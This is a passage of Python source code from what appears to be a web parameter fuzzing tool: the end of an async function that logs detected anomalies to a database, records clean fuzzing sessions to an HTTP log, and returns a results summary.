                                        outcome="ANOMALY",
                                        http_status=resp.status_code,
                                        response_signature=",".join(anomalies)[:255],
                                        notes=f"Detected anomaly: {', '.join(anomalies)} (Status: {resp.status_code})"
                                    )
                                    db.add(cap)
                                    db.commit()
                                    db.refresh(cap)
                                    item["captured_payload_id"] = cap.id
                                finally:
                                    db.close()
                            except Exception:
                                from mcp_core import diag
                                diag.exc("fuzzer: anomaly logging / Payload Vault persistence failed")
                    except Exception as e:
                        item["error"] = str(e)
                        item["anomalies"] = ["TRANSPORT_ERROR"]
    
                    results.append(item)
    
            tasks = [_fuzz_worker(i, p) for i, p in enumerate(payloads)]
            await asyncio.gather(*tasks)
    finally:
        was_aborted = abort_event.is_set()
        unregister_fuzzer_job(job_key)

    # Sort results by ID
    results.sort(key=lambda x: x["id"])

    # Count anomalies
    flagged_count = sum(1 for r in results if len(r["anomalies"]) > 0)

    # Ensure clean fuzzing session is recorded in HttpLog if no anomalies triggered individual logs
    if flagged_count == 0 and not was_aborted:
        try:
            from backend.forward_proxy import _dispatch_log
            import urllib.parse
            parsed_base = urllib.parse.urlparse(baseline_url)
            await _dispatch_log({
                "project": project,
                "agent_id": agent_id,
                "source": "FUZZER",
                "method": method,
                "url": baseline_url,
                "host": parsed_base.netloc,
                "path": parsed_base.path or "/",
                "status_code": baseline_result.get("status_code", 200),
                "duration_ms": baseline_result.get("duration_ms", 0),
                "request_headers": baseline_headers,
                "request_body": baseline_body,
                "response_headers": {},
                "response_body": json.dumps({"total_payloads": len(payloads), "anomalies_detected": 0, "status": "CLEAN"}),
                "reasoning": f"[Parameter Fuzzer Complete: {len(payloads)} payloads tested, 0 anomalies]",
                "flag_status": "CLEAN",
                "finding_title": "",
                "finding_severity": "INFO"
            })
        except Exception:
            from mcp_core import diag
            diag.exc("fuzzer: clean-session log dispatch failed")

    return {
        "baseline": baseline_result,
        "total_payloads": len(payloads),
        "anomalies_detected": flagged_count,
        "aborted": was_aborted,
        "results": results
    }
